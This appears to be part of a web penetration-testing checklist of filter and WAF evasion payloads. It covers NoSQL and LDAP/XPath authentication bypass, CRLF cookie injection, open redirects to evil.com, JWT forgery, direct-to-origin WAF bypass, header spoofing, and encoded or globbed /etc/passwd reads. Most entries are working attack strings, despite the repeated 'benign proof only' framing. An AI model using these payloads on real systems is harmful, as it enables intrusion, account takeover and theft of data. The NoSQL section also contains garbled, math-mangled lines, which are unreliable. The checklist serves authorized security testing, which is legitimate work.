Use UTF-16 / different XML encoding declaration so the filter's byte-pattern misses it.
Or CDATA-wrap / entity-encode parts of the DTD.
 BLOCKED: <!ENTITY x SYSTEM ...>
 EVADED: UTF-16-encoded DTD   |   encoding="UTF-7" (legacy)
 WHY IT WORKS: The signature filter scans one encoding; the parser accepts the re-encoded DTD.
 CONFIRM: Entity processed.
~~~~

### NoSQL evasion
<span class="tag">`[AdvWebPentestChecklist]`</span>

~~~~text
When NoSQL (Mongo etc.) input is filtered.  Benign proof only — prove and stop.
 P2 Operator injection via params / JSON
 WHEN: A login or filter uses NoSQL.
In JSON: {"user":"admin","pass":{"$ne":null}} (not-equal matches any).
As query params: user[ne]=x or pass[gt]= .
regex, where for data extraction.
 BLOCKED: pass=secret
 EVADED: {"pass":{"ne":null}}   |   pass[ne]=x   |   pass[$regex]=^a
 WHY IT WORKS: Operators change the query logic to always-true / to leak data char-by-char.
 CONFIRM: Auth bypass / boolean differential.
 P2 $where / JS injection
 WHEN: The backend allows $where with JS.
Inject {"$where":"sleep(5000)"} for time-based blind.
Or {"$where":"this.pass.match(/^a/)"} to extract.
 BLOCKED: (blind)
 EVADED: {"$where":"sleep(5000)||true"}
 WHY IT WORKS: Server-side JS runs, giving time-based/boolean oracles.
 CONFIRM: Repeatable delay / boolean change.
 P2 Encoding / content-type switch
 WHEN: Form filter blocks the operator syntax.
Switch to JSON body (Content-Type: application/json) so [$ne] becomes a real object.
Some WAFs only parse form grammar.
 BLOCKED: user[$ne]=x  (blocked in form)
 EVADED: JSON: {"user":{"$ne":"x"}}
 WHY IT WORKS: The operator is expressed natively in JSON, past the form-only filter.
 CONFIRM: Operator takes effect.
 P2 Confirm & extract safely
 WHEN: You have operator injection.
Confirm with ne/gt auth bypass (benign), or a single-char $regex leak.
Extract only a benign marker; hand full extraction to the tester.
 BLOCKED: (confirmed)
 EVADED: pass[$regex]=^bbr   (prove one char)
 WHY IT WORKS: A single-char regex match proves blind extraction without dumping data.
 CONFIRM: Boolean differs for the matching char.
As query params: user[
𝑛
𝑒
]
=
𝑥
𝑜
𝑟
𝑝
𝑎
𝑠
[
ne]=xorpass[gt]= .
𝑔
,
regex,where for data extraction.
 EVADED: {"pass":{"
Invalid equationne]=x   |   pass[$regex]=^a
Confirm with
ne/gt auth bypass (benign), or a single-char $regex leak.
~~~~

### LDAP / XPath / CRLF / Redirect / JWT / Deser evasion
<span class="tag">`[AdvWebPentestChecklist]`</span>

~~~~text
Grab-bag of filter bypasses for other classes.  Benign proof only — prove and stop.
 P2 LDAP injection wildcards
 WHEN: A search/login uses LDAP.
Inject * for wildcard, )(uid= , )(|(uid= to break the filter.
Blind: boolean via )(cn=a* vs )(cn=z*.
 BLOCKED: uid=admin
 EVADED: uid=)(uid=))(|(uid=*
 WHY IT WORKS: LDAP special chars alter the filter to always-true / enumerate.
 CONFIRM: Auth bypass / boolean differential.
 P2 XPath injection
 WHEN: An XML-backed login/query.
' or '1'='1 ; break out with ']|//user|//*['.
Blind boolean: string-length / substring oracles.
 BLOCKED: user=admin
 EVADED: ' or '1'='1   |   ']|//user/*|a['
 WHY IT WORKS: XPath operators change the node selection to return everything.
 CONFIRM: Auth bypass / data returned.
 P2 CRLF / header injection
 WHEN: Input reflects into a response header or log.
Inject %0d%0a to add headers: %0d%0aSet-Cookie: x=1 , or split the response.
Double-encode %250d%250a if the first decode is filtered.
 BLOCKED: redirect=/home
 EVADED: /home%0d%0aSet-Cookie:%20sessionid=attacker
 WHY IT WORKS: The CRLF starts a new header line the app didn't intend.
 CONFIRM: Injected header appears in the response.
 P2 Open-redirect allow-list bypass
 WHEN: redirect is restricted to same-origin.
//evil.com , /\evil.com , https://target.com@evil.com , https://target.com.evil.com.
%2f%2fevil, whitelisted-prefix.evil, unicode dot evil%E3%80%82com.
 BLOCKED: ?next=//evil.com  (blocked)
 EVADED: ?next=https://target.com@evil.com   |   ?next=/\evil.com
 WHY IT WORKS: The validator's host parse differs from the browser's; the redirect lands off-site.
 CONFIRM: 30x to your domain.
 P2 JWT alg / confusion
 WHEN: Auth uses a JWT.
alg:none (strip signature); RS→HS confusion (sign with the public key as HMAC secret).
Weak HMAC secret → crack with hashcat; kid header injection (path/SQL).
 BLOCKED: (valid JWT)
 EVADED: alg:none + tampered claims   |   RS256→HS256 with public key as secret
 WHY IT WORKS: The server trusts the attacker-chosen alg / a crackable secret, so a forged token validates.
 CONFIRM: Forged token accepted (role/sub = victim/admin).
 P2 Deserialization signature evasion / detection
 WHEN: A serialized blob is signed or you must detect blindly.
Identify the format by prefix (rO0AB Java, O:4 PHP, gASV pickle, AAEAAAD .NET).
Safe detect: Java URLDNS gadget → OOB DNS (no RCE). If MAC/secret leaks, forge.
Hand RCE weaponization to the tester.
 BLOCKED: (signed/blind blob)
 EVADED: ysoserial URLDNS → OOB callback (detection only)
 WHY IT WORKS: URLDNS proves the sink deserializes without running code; forging needs the leaked key.
 CONFIRM: OOB DNS hit confirms deserialization.
~~~~

### Transport / WAF (all classes)
<span class="tag">`[AdvWebPentestChecklist]`</span>

~~~~text
Generic transport-layer tricks that help every class.  Benign proof only — prove and stop.
 P2 Direct-to-origin (bypass the CDN/WAF)
 WHEN: A WAF/CDN fronts the app.
Find the origin IP (Shodan cert/favicon, historical DNS, SecurityTrails) — see the Shodan/origin recon page.
curl the origin with the real Host header: curl -sk https://<origin-ip>/ -H 'Host: target'.
Send attacks straight to the origin; the WAF never sees them.
 BLOCKED: https://www.target/ (WAF)
 EVADED: curl https://<origin-ip>/path -H 'Host: www.target'
 WHY IT WORKS: If the origin accepts direct connections, the edge WAF is entirely bypassed.
 CONFIRM: Blocked payloads now succeed against the origin.
 P2 HTTP/2 → HTTP/1.1 downgrade & header tricks
 WHEN: The WAF parses HTTP/1.1 differently from the backend.
Send via HTTP/2 or downgrade; use header casing/duplication the WAF normalizes differently.
Overlong / duplicate Content-Length / Transfer-Encoding (also see request smuggling).
 BLOCKED: (blocked HTTP/1.1 request)
 EVADED: HTTP/2 request, or duplicated/odd-cased headers
 WHY IT WORKS: Parser differentials between the WAF and origin let a payload reach the app unexamined.
 CONFIRM: Request reaches the backend intact.
 P2 Chunked / multipart body smuggling
 WHEN: The WAF inspects the body one way.
Send the injectable field as a multipart part with odd boundaries, or chunk-encode the body.
Split the payload across chunk boundaries so no single chunk matches a rule.
 BLOCKED: id=' OR 1=1 (body-inspected)
 EVADED: chunked body with the payload split across chunks
 WHY IT WORKS: The WAF reassembles chunks differently (or not at all) from the origin.
 CONFIRM: Reassembled payload executes.
 P2 Source-IP spoof headers (rate-limit / ACL)
 WHEN: You're rate-limited or IP-ACL'd.
Rotate X-Forwarded-For / X-Real-IP / True-Client-IP / CF-Connecting-IP per request.
For internal-only paths, try XFF: 127.0.0.1 and X-Forwarded-Host: localhost.
 BLOCKED: 429 after N requests
 EVADED: X-Forwarded-For: <random IP each request>
 WHY IT WORKS: A keyed limiter/ACL trusts the spoofable header as the client identity.
 CONFIRM: Requests continue / internal path opens.
 P2 Oversized request (inspection cap)
 WHEN: The WAF only inspects the first N KB.
Pad the body with junk before the payload (also used in SQLi); push the attack past the cap.
Or send many params so inspection times out (Akamai param-count trick, if allowed).
 BLOCKED: (small blocked request)
 EVADED: <large junk> + payload
 WHY IT WORKS: Inspection size/time caps leave the tail of a large request unexamined.
 CONFIRM: Payload past the cap runs.
 P2 Base64 / alternate decoding the app does
 WHEN: A value 403s but the app decodes base64.
If other params are base64, try base64 of the payload: /etc/passwd → L2V0Yy9wYXNzd2Q=.
Only works where the APP itself decodes the value.
 BLOCKED: path=/etc/passwd (403)
 EVADED: path=L2V0Yy9wYXNzd2Q=
 WHY IT WORKS: The WAF sees opaque base64; the app decodes it into the real attack.
 CONFIRM: Decoded payload executes.
 P2 Shell-glob in filtered file reads
 WHEN: /etc/passwd substring is filtered (reaches a shell).
/e?c/?asswd , /e*c/*asswd , /??c/?asswd (Hussein).
Only where the value reaches a shell that expands globs.
 BLOCKED: /etc/passwd (filtered)
 EVADED: /e?c/?asswd   |   /??c/?asswd
 WHY IT WORKS: The glob expands to the real path after the substring filter passes.
 CONFIRM: File read succeeds.
 P2 Confirm the bypass, then report the real bug
 WHEN: An evasion worked — keep discipline.
Prove the UNDERLYING bug with benign proof (id/whoami/OOB/cross-account read).
Note in the report that WAF-bypass testing was used (only if the program allows it).
Retest the same bypass on sibling/clone/origin hosts.
 BLOCKED: (bypass found)
 EVADED: benign proof of the real vuln + note the evasion used
 WHY IT WORKS: The evasion is a means; the finding is the underlying vuln, reported responsibly.
 CONFIRM: Benign proof of the real vulnerability.
~~~~
